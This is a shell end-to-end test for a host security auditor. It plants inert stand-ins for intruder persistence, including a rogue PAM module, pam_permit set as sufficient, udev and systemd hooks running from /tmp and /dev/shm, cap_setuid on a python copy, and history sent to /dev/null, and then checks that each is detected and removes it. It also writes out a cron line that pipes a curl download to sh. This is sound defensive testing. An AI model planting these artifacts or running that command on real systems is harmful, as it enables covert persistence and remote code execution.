#!/bin/sh
# Copyright (c) 2026 TRUValue Information Security
# truvis.thornton@truv.is
# https://truv.is
# SPDX-License-Identifier: MIT
# The second pass of checks (security::baseline, security::persist), each shown as found, then
# made to fail with an inert stand-in for what an intruder or a careless change leaves, then put
# back (with the fix, where there is one):
#   a PAM module no package installed, and pam_permit as sufficient (Plague, MEDUSA);
#   a udev rule that runs a program from a hidden /tmp directory (sedexp; its match never fires);
#   a unit whose program sits in /usr/bin but no package installed it (RotaJakiro), and a drop-in
#     running from /dev/shm;
#   a cron line that pipes a download to a shell (Kinsing; the address is TEST-NET-3, never run);
#   history sent to /dev/null (Plague); cap_setuid on a copy of python (GTFOBins);
#   a group-writable command; a home and a .bashrc others can change; the shadow group with a
#   member; opasswd and /etc/shells too open; no inactivity lock; an SSH key on a no-login
#   account whose forced command runs from /tmp.
# Nothing planted ever runs: the cron file is removed before the minute is out and the rule
# matches no device. Runs as root in a booted container or a VM.
#   sh e2e-persist.sh [path to ctrlpanel]
#   (on a VM, after the reboot the audit fix needs) sh e2e-persist.sh [path] --after-reboot
#   (and after the next one) sh e2e-persist.sh [path] --after-second-reboot
CP=${1:-/work/ctrlpanel}
pass=0 fail=0
ok() { pass=$((pass + 1)); echo "  ok    $1"; }
bad() { fail=$((fail + 1)); echo "  FAIL  $1"; }
section() { echo; echo "== $1"; }
O=/tmp/e2e-persist; mkdir -p $O
# the status of one check, and of several at once (one audit for all)
st() { $CP audit --json 2>/dev/null | python3 -c "import json,sys; print(next(c['status'] for c in json.load(sys.stdin)['checks'] if c['id']=='$1'))"; }
expect() { s=$(st "$1"); if [ "$s" = "$2" ]; then ok "$1: $2 $3"; else bad "$1: $s, expected $2 $3"; $CP audit --json 2>/dev/null | python3 -c "import json,sys; c=next(c for c in json.load(sys.stdin)['checks'] if c['id']=='$1'); print('        ', c['detail']); [print('        ', i) for i in c.get('items',[])[:6]]"; fi; }
# expect one of several (the as-found state differs by distribution)
expect_in() { s=$(st "$1"); case " $2 " in *" $s "*) ok "$1: $s $3";; *) bad "$1: $s, expected one of $2 $3";; esac; }
. /etc/os-release
echo "$PRETTY_NAME, $(systemd-detect-virt 2>/dev/null)"
if [ "${2:-}" = --after-reboot ]; then
    # after the reboot the log-audit-immutable fix asked for: locked now. Rolled back, the rules
    # stay locked until the next boot (augenrules won't rebuild them while they are), but the
    # check already reads what that boot loads (rules.d)
    expect log-audit-immutable pass "(after the reboot)"
    auditctl -s | grep -q '^enabled 2' && ok "  auditctl -s: enabled 2" || bad "  $(auditctl -s | grep enabled)"
    $CP rollback "$(cat /root/.cpck-audit-change)" --yes > $O/rb-audit.txt 2>&1 && ok "rolled back" || { bad "rollback failed"; tail -3 $O/rb-audit.txt; }
    [ ! -e /etc/audit/rules.d/99-ctrlpanel-finalize.rules ] && ok "  the rules.d file is gone" || bad "  the rules.d file is still there"
    expect log-audit-immutable fail "(unlocked from the next boot; run with --after-second-reboot after it)"
    echo; echo "passed $pass, failed $fail"; [ $fail = 0 ]; exit
fi
if [ "${2:-}" = --after-second-reboot ]; then
    auditctl -s | grep -q '^enabled 1' && ok "auditctl -s: enabled 1 (unlocked again)" || bad "$(auditctl -s | grep enabled)"
    expect log-audit-immutable fail "(as shipped again)"
    rm -f /root/.cpck-audit-change
    echo; echo "passed $pass, failed $fail"; [ $fail = 0 ]; exit
fi
in_ct=0; { systemd-detect-virt -cq 2>/dev/null || [ -f /.dockerenv ] || [ -f /run/.containerenv ]; } && in_ct=1
LIBSEC=$(for d in /usr/lib/x86_64-linux-gnu/security /usr/lib64/security /usr/lib/security; do [ -f $d/pam_permit.so ] && { echo $d; break; }; done)

section "as found"
$CP audit --json > $O/found.json 2>/dev/null
python3 - $O/found.json <<'PY'
import json, sys
ids = "upd-os-supported upd-reboot-pending files-system-binaries acct-home-dotfiles acct-inactive acct-shadow-group files-opasswd files-shells svc-mta-local log-audit-immutable kernel-module-lockdown kernel-io-uring auth-pam-stack persist-udev-run persist-systemd-units persist-suspicious log-shell-history priv-file-caps".split()
c = {x['id']: x for x in json.load(open(sys.argv[1]))['checks']}
for i in ids:
    print(f"  {i:24} {c[i]['status']:5} {c[i]['detail'][:110]}")
PY
# a stock system has none of the intruders' artifacts
for id in auth-pam-stack persist-udev-run persist-systemd-units persist-suspicious log-shell-history; do
    expect_in $id "pass na info" "(stock)"
done
expect_in priv-file-caps "pass warn" "(stock)"

section "PAM"
if [ -n "$LIBSEC" ]; then
    cp $LIBSEC/pam_permit.so $LIBSEC/pam_cpck.so
    printf 'auth optional pam_cpck.so\n' > /etc/pam.d/cpck
    expect auth-pam-stack fail "(a module no package installed, loaded)"
    rm -f /etc/pam.d/cpck
    # pam_permit as sufficient in a stack people log in through (polkit-1 here; Arch ships it in
    # system-services, which authenticates nobody, and that isn't flagged)
    pk=0; [ -e /etc/pam.d/polkit-1 ] && pk=1 && cp -a /etc/pam.d/polkit-1 $O/polkit-1
    printf 'auth sufficient pam_permit.so\n' > /etc/pam.d/polkit-1
    expect auth-pam-stack fail "(pam_permit sufficient in polkit-1; the unloaded module warns too)"
    if [ $pk = 1 ]; then cp -a $O/polkit-1 /etc/pam.d/polkit-1; else rm -f /etc/pam.d/polkit-1; fi
    expect auth-pam-stack warn "(only the module no package installed, not loaded)"
    rm -f $LIBSEC/pam_cpck.so
    expect_in auth-pam-stack "pass info" "(put back)"
else
    echo "  (no PAM module directory)"
fi

section "udev"
mkdir -p /etc/udev/rules.d
echo 'KERNEL=="cpck-never", RUN+="/tmp/.cpck/run"' > /etc/udev/rules.d/99-cpck.rules
expect persist-udev-run fail "(RUN from a hidden /tmp directory)"
rm -f /etc/udev/rules.d/99-cpck.rules
expect_in persist-udev-run "pass na" "(put back)"

section "systemd units"
cp /bin/true /usr/bin/cpck-daemon
printf '[Unit]\nDescription=cpck\n[Service]\nExecStart=/usr/bin/cpck-daemon\n' > /etc/systemd/system/cpck.service
expect persist-systemd-units fail "(a program in /usr/bin no package installed)"
rm -f /etc/systemd/system/cpck.service
mkdir -p /etc/systemd/system/cron.service.d
printf '[Service]\nExecStartPost=/dev/shm/cpck\n' > /etc/systemd/system/cron.service.d/cpck.conf
expect persist-systemd-units fail "(a drop-in running from /dev/shm)"
rm -rf /etc/systemd/system/cron.service.d/cpck.conf
rmdir /etc/systemd/system/cron.service.d 2>/dev/null
expect_in persist-systemd-units "pass na" "(put back)"

section "cron"
mkdir -p /etc/cron.d
echo '*/30 * * * * root curl -s http://203.0.113.9/x | sh' > /etc/cron.d/cpck
expect persist-suspicious fail "(a download piped to a shell)"
rm -f /etc/cron.d/cpck
expect persist-suspicious pass "(put back)"

section "history"
[ -e /root/.bash_history ] && mv /root/.bash_history $O/history
ln -s /dev/null /root/.bash_history
expect log-shell-history fail "(root's history linked to /dev/null)"
rm -f /root/.bash_history
[ -e $O/history ] && mv $O/history /root/.bash_history
echo 'unset HISTFILE' > /etc/profile.d/cpck.sh
expect log-shell-history fail "(unset HISTFILE in profile.d)"
rm -f /etc/profile.d/cpck.sh
expect log-shell-history pass "(put back)"

section "file capabilities"
PY=$(command -v python3)
if command -v setcap >/dev/null && [ -n "$PY" ]; then
    cp "$(readlink -f $PY)" /usr/local/bin/cpck-python
    setcap cap_setuid+ep /usr/local/bin/cpck-python
    expect priv-file-caps fail "(cap_setuid on a copy of python)"
    rm -f /usr/local/bin/cpck-python
    expect_in priv-file-caps "pass warn" "(put back)"
else
    echo "  (no setcap)"
fi

section "system commands"
expect_in files-system-binaries "pass fail" "(as found)"
before=$(st files-system-binaries)
m0=$(stat -c %a /usr/bin/cpck-daemon)
chmod g+w /usr/bin/cpck-daemon
expect files-system-binaries fail "(a group-writable command)"
$CP fix files-system-binaries --yes > $O/fix-sysbin.txt 2>&1 && ok "fixed" || { bad "fix failed"; tail -3 $O/fix-sysbin.txt; }
[ "$(stat -c %a /usr/bin/cpck-daemon)" = "$m0" ] && ok "  /usr/bin/cpck-daemon is $m0 again" || bad "  mode $(stat -c %a /usr/bin/cpck-daemon), was $m0"
rm -f /usr/bin/cpck-daemon
[ "$before" = pass ] && expect files-system-binaries pass "(put back)"

section "homes and dot files"
id cpck >/dev/null 2>&1 || useradd -m -s /bin/sh cpck
chmod 0755 /home/cpck; touch /home/cpck/.bashrc; chown cpck: /home/cpck/.bashrc; chmod 0666 /home/cpck/.bashrc
expect acct-home-dotfiles fail "(a 0755 home and a 0666 .bashrc)"
$CP fix acct-home-dotfiles --yes > $O/fix-homes.txt 2>&1 && ok "fixed" || { bad "fix failed"; tail -3 $O/fix-homes.txt; }
[ "$(stat -c %a /home/cpck)" = 750 ] && [ "$(stat -c %a /home/cpck/.bashrc)" = 644 ] && ok "  home 0750, .bashrc 0644" || bad "  home $(stat -c %a /home/cpck), .bashrc $(stat -c %a /home/cpck/.bashrc)"

section "the shadow group, opasswd, /etc/shells"
if getent group shadow >/dev/null; then
    expect acct-shadow-group pass "(as found)"
    gpasswd -a cpck shadow >/dev/null
    expect acct-shadow-group fail "(cpck in the shadow group)"
    gpasswd -d cpck shadow >/dev/null
    expect acct-shadow-group pass "(put back)"
fi
mkdir -p /etc/security
op=0; [ -e /etc/security/opasswd ] && op=1 && cp -a /etc/security/opasswd $O/opasswd
touch /etc/security/opasswd; chmod 0644 /etc/security/opasswd
expect files-opasswd fail "(0644)"
$CP fix files-opasswd --yes > /dev/null 2>&1 && ok "fixed" || bad "fix failed"
[ "$(stat -c %a /etc/security/opasswd)" = 600 ] && ok "  0600" || bad "  mode $(stat -c %a /etc/security/opasswd)"
if [ $op = 1 ]; then cp -a $O/opasswd /etc/security/opasswd; else rm -f /etc/security/opasswd; fi
m=$(stat -c %a /etc/shells); chmod 0666 /etc/shells
expect files-shells fail "(0666)"
chmod "$m" /etc/shells
expect files-shells pass "(put back)"

section "inactivity lock"
cp -a /etc/default/useradd $O/useradd 2>/dev/null
echo 'cpck:cpck-pass-1' | chpasswd
expect acct-inactive fail "(INACTIVE unset, cpck with a password)"
$CP fix acct-inactive --yes > $O/fix-inactive.txt 2>&1 && ok "fixed" || { bad "fix failed"; tail -3 $O/fix-inactive.txt; }
[ "$(awk -F: '$1=="cpck"{print $7}' /etc/shadow)" = 35 ] && ok "  cpck locks 35 days after expiry" || bad "  cpck: $(awk -F: '$1=="cpck"{print $7}' /etc/shadow)"
grep -q '^INACTIVE=35' /etc/default/useradd && ok "  useradd -D: INACTIVE=35" || bad "  $(grep INACTIVE /etc/default/useradd)"

section "an SSH key on a no-login account, forced command from /tmp"
id cpcksvc >/dev/null 2>&1 || useradd -r -m -d /var/lib/cpcksvc -s /usr/sbin/nologin cpcksvc 2>/dev/null || useradd -r -m -d /var/lib/cpcksvc -s /sbin/nologin cpcksvc
mkdir -p /var/lib/cpcksvc/.ssh
printf 'command="/tmp/.cpck/run" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq9pV3Iy3HGeYrQkzA2HFk9vRjF0wl4sKTaTnyTe7wN cpck\n' > /var/lib/cpcksvc/.ssh/authorized_keys
expect ssh-keys-audit fail "(command= from /tmp is no limit)"
printf 'command="/usr/bin/rsync --server --sender -logDtpre.iLsfxCIvu . /srv",restrict ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq9pV3Iy3HGeYrQkzA2HFk9vRjF0wl4sKTaTnyTe7wN cpck\n' > /var/lib/cpcksvc/.ssh/authorized_keys
expect_in ssh-keys-audit "pass warn info na" "(a packaged forced command, restricted)"

if [ $in_ct = 0 ]; then
    section "the kernel and auditing (a machine with its own kernel)"
    expect_in kernel-module-lockdown "pass warn" "(QEMU without Secure Boot: lockdown none, unless module.sig_enforce)"
    if [ -e /proc/sys/kernel/io_uring_disabled ]; then
        u0=$(cat /proc/sys/kernel/io_uring_disabled)
        sysctl -qw kernel.io_uring_disabled=0
        expect kernel-io-uring fail "(0: everyone)"
        $CP fix kernel-io-uring --yes > $O/fix-iou.txt 2>&1 && ok "fixed" || { bad "fix failed"; tail -3 $O/fix-iou.txt; }
        [ "$(cat /proc/sys/kernel/io_uring_disabled)" = 1 ] && ok "  io_uring_disabled = 1 now" || bad "  $(cat /proc/sys/kernel/io_uring_disabled)"
        id=$(sed -n 's/.*rollback \([^`]*\)`.*/\1/p' $O/fix-iou.txt | head -1)
        $CP rollback "$id" --yes > /dev/null 2>&1 && ok "rolled back" || bad "rollback $id failed"
        sysctl -qw kernel.io_uring_disabled=$u0
    fi
    touch /run/reboot-required
    expect upd-reboot-pending warn "(/run/reboot-required)"
    rm -f /run/reboot-required
    if command -v auditctl >/dev/null && systemctl is-active -q auditd; then
        expect log-audit-immutable fail "(as shipped: rules not locked)"
        $CP fix log-audit-immutable --yes > $O/fix-audit.txt 2>&1 && ok "fixed" || { bad "fix failed"; tail -3 $O/fix-audit.txt; }
        grep -qx -- '-e 2' /etc/audit/audit.rules && ok "  audit.rules ends with -e 2" || bad "  $(tail -2 /etc/audit/audit.rules)"
        expect log-audit-immutable warn "(locked at the next boot; run with --after-reboot after it)"
        sed -n 's/.*rollback \([^`]*\)`.*/\1/p' $O/fix-audit.txt | head -1 > /root/.cpck-audit-change
    fi
fi

section "clean up"
userdel -r cpck >/dev/null 2>&1; userdel -r cpcksvc >/dev/null 2>&1
[ -e $O/useradd ] && cp -a $O/useradd /etc/default/useradd
for f in /usr/bin/cpck-daemon /usr/local/bin/cpck-python /etc/cron.d/cpck /etc/profile.d/cpck.sh /etc/udev/rules.d/99-cpck.rules /etc/pam.d/cpck /etc/systemd/system/cpck.service; do [ -e $f ] && bad "left behind: $f"; done
ok "nothing planted is left"

echo
echo "passed $pass, failed $fail"
[ $fail = 0 ]
